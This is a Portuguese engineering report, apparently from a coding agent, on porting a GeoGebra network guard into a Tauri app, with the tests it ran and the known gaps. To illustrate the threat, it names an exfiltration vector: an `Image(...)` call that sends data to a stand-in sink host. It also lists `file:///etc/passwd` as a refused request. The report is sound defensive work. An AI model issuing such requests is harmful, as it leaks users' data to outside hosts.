# RESULTADO B.11 — GGB-05: guarda de rede do GeoGebra (`ggbOnlineAllowed`)

Fatia B.11 GGB-05 (branch `t3/ggb05-guarda-rede-geogebra`, base
`6619387`). Só `summa-nativo/`; `casca-real/src/` intocado
(fidelidade 673). Nenhum lançamento de app nesta fatia (sem contato
com dado real; os testes são Node/VM e Rust puros, sem a guarda de
isolamento precisar de spawn).

## Onde a 1.5.3 decide (leitura em `/tmp/summa-nativo-ref`, só leitura)

| Papel | Fiel (1.5.3) |
|---|---|
| Modo online × offline | `desk/geogebra-host.cjs:144` `offline = !!readInstalledPack(ggbPackDir)` ao criar a view; offline carrega `mesa-ggb://app/ggb.html` (`loadAppletDocument`, linha 117), online carrega o `ggb.html` local (`loadFile`, linha 118), que baixa `https://www.geogebra.org/apps/deployggb.js` |
| Offline (pacote) | `installOfflineSession` (`desk/ggb-pack-protocol.cjs:83`): protocolo `mesa-ggb:` + `blockNetwork` (linha 70) — http/https/ws/wss/ftp cancelados, URL inválida também; log `rede recusada no GeoGebra offline: <url>` |
| Online (sem pacote) | `installOnlineSession` (linha 125) com `{appDir: dirname(ggbPage)}`: cancela o que `ggbOnlineAllowed` (linha 105) recusar; log `rede recusada no GeoGebra online: <url>` |
| `ggbOnlineAllowed` | `data:`/`blob:` passam; http/https/ws/wss/ftp só com host casando `(^|\.)geogebra\.org$`; `mesa-ggb:` passa; `file:` só com caminho real dentro do `appDir` (symlink para fora recusado); resto (inclusive `javascript:` e não-URL) não sai |
| Textos de recusa | Só log (`appendLog('ggb', …)`), sem UI; teto de 5 por sessão da view (`blocked++ < 5` no host, linhas 148-154), URL cortada em 200 (`String(url).slice(0, 200)`) |
| Vetor nomeado | Um `evalCommand` do tutor como `Image("https://sink.exemplo/p.png?d=DADOS")` ou `Image("file:///...")` nem sai da sessão (comentário em `ggb-pack-protocol.cjs:88-94`; matriz em `desk/tests/ggb-online-filter.test.mjs`) |

## O que o porte tinha (antes)

- `src-tauri/src/ggb.rs`: só o protocolo `mesa-ggb://` (página + pacote,
  guarda de caminho) e a loja das guardadas. Nenhum predicado de rede.
- `casca-real/ggb-quadro.mjs`: `urlDoQuadro()` troca entre
  `mesa-ggb://app/ggb.html` (offline, via `configCasca.ggbPack` do Rust
  em `shim-boot.mjs:882`) e `./ggb.html` (web) — e nada mais filtrava:
  no modo web, um pedido do applet para qualquer host saía do WKWebView;
  no offline, um `fetch`/`Image` para a web também saía. O Tauri não tem
  `webRequest` por iframe (a sessão do Electron não tem equivalente), e
  o `csp` do `tauri.conf.json` segue `null`.

## A guarda equivalente (esta fatia)

O documento do applet é o mesmo nos dois modos, então a execução mora
nele, antes do `deployggb.js` — o lugar que o `webRequest` ocupava:

1. **`public/ggb.html`** (bloco "Guarda de rede GGB-05", logo após o
   `OFFLINE`): mesmo predicado nos dois modos (offline: nenhum protocolo
   de rede; online: `geogebra.org` e subdomínios, a própria origem — o
   `file:` do app da fiel, que no porte é a origem `tauri:`/`mesa-ggb:`
   da página —, `data:`, `blob:`, `mesa-ggb:`). Embrulha fetch,
   `XMLHttpRequest.open`/`send` (bloqueado dispara `error`, como o
   cancelamento fiel), WebSocket, EventSource, Worker, o setter de
   `HTMLImageElement.src` e `navigator.sendBeacon`: pedido recusado não
   chama o original e avisa o pai (`summa-ggb-rede-recusada`, com a URL
   e o modo). Pedido permitido passa transparente.
2. **`casca-real/ggb-shim.mjs`**: `textoRedeRecusadaGgb(url, offline)`
   com o texto fiel (corte em 200) e a ponte aceitando o aviso
   (`aoRedeRecusada`), no padrão do link externo da R7.
3. **`casca-real/ggb-quadro.mjs`**: o aviso vira
   `registrarReal('ggbRedeRecusada', texto)` com o teto fiel de 5 por
   documento (zera em `aoCarregarDocumento`, como o contador do host por
   view). `casca.html` regenerado (`gerar-shim-casca.mjs`, CSP novo).
4. **`src-tauri/src/ggb.rs`** (predicado canônico, puro):
   `ggb_online_permitido` (a matriz fiel, com `file:` por caminho real
   e symlink recusado), `rede_offline_bloqueada` (o predicado do
   `blockNetwork`), `rede_permitida(offline, …)` com o modo vindo do
   pacote (`pack_instalado`) e `texto_rede_recusada` com os textos
   fiéis. Sem uso em caminho de produção além do teste — a execução é
   a da página; o Rust é a especificação conferível e a costura dos
   testes anteriores do módulo.

Sem mudança visível além do fiel: modo, URLs do documento, textos de
carregamento/falha (`ggb.html`, `ggb.err.appletTimeout*` por
`configGgb().offline`) e o log são os mesmos; o que muda é só o pedido
que a fiel já recusava e o porte deixava sair.

## Testes (saídas reais)

- Novo nomeado `tests/casca-ggb05-rede.test.mjs` (5 testes):
  a guarda da página em VM nos dois modos — online permitido × offline
  forçado (nem `geogebra.org` sai offline), fetch/XHR/WebSocket/
  EventSource/Worker/imagem/beacon, sink na web e em `127.0.0.1`,
  `file:///etc/passwd` e `javascript:` recusados online; textos fiéis
  com corte em 200; ponte do aviso; e a cadeia real
  iframe fake → ponte → `registrarReal` com o teto de 5 e o reinício
  no documento novo. 5 pass, 0 fail.
- Rust (`src-tauri/src/ggb.rs`): `guarda_online_so_geogebra_e_o_app`
  (a matriz do `ggb-online-filter.test.mjs` fiel, mais symlink para
  fora recusado) e `guarda_offline_forca_sem_rede_e_textos_fieis`
  (pacote conferido vira offline dos dois predicados; textos exatos).
  `cargo test --lib` pela trava `comum/pesado.sh` com o
  `CARGO_TARGET_DIR` compartilhado (`target-tauri`): **154 passed,
  0 failed, 1 ignored** — os dois `guarda_*` entre eles.
- `npm test`: **534 pass, 0 fail** (inclui os 5 novos). A worktree
  nasceu sem `node_modules`; a suíte rodou com o `node_modules`
  gitignoreado ligado por symlink do checkout irmão mais recente
  (sem tocar arquivo versionado).
- `npm run check`: `check: sintaxe ok em 231 arquivos.`
- `npm run verify:fidelidade`: `verify:fidelidade: ok — 673 arquivos
  conferem com desk/src v1.5.3 (nenhum byte divergiu).`
- `casca.html` regenerado (CSP `sha256-Uw6XwjVPGh6hC2ap8Z3TYl9OR3Z5ElVwjjAgxfAEo6U=`,
  3 ocorrências); `casca-real/src/` intocado.

## Limites honestos

- **Sem sonda em WKWebView real nesta fatia** (a entrega pede npm/cargo/
  fidelidade, sem captura): a prova da página é em VM com fakes, como a
  da R7. O comportamento dos embrulhos dentro do applet real (ex.: o
  caminho interno de um `Image(...)` do GeoGebra) não foi exercitado ao
  vivo; se o applet capturar referências antes desta guarda ou usar um
  canal não embrulhado, o pedido escapa — na fiel, o `webRequest`
  cobria tudo, inclusive subresource de elemento.
- **`<script>`/`<link>`/CSS criados pelo applet** não são interceptáveis
  em JS e ficam fora (o `<script>` do próprio `ggb.html` sai só para o
  `deployggb.js` permitido ou para o pacote). Fechar isso no porte
  pediria CSP por documento ou delegate nativo — decisão para o Duet,
  fora desta fatia (um CSP errado quebraria o applet visivelmente).
- O log do porte passa pelo `registrarReal`, que trunca o detalhe em
  160 caracteres do JSON: o texto fiel é montado inteiro no quadro
  (URL até 200), mas a linha `REAL desk.ggbRedeRecusada` pode cortar o
  fim de uma URL longa — diferença só do log, sem UI.
- `blob:` de qualquer origem passa online, como na fiel (`blob:` sempre
  permitido); o mesmo vale para `data:`.

PARIDADE (`summa-nativo/fase-1/PARIDADE.md`): só a nota GGB-05 sem
caixa própria na seção GeoGebra; nenhuma caixa mudou.
